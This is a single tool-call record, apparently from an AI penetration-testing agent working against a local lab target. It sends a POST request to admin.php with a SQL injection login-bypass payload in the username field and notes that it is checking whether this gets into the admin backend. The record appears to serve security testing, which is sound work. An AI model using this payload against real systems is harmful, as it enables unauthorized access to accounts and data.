# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否绕过登录进入后台","directly_call_identifier":"test_sqli_auth_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1'-- -\u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/admin.php"},"next_movements":[{"id":"auth_sqli_bypass","op":"doing"}]}
```

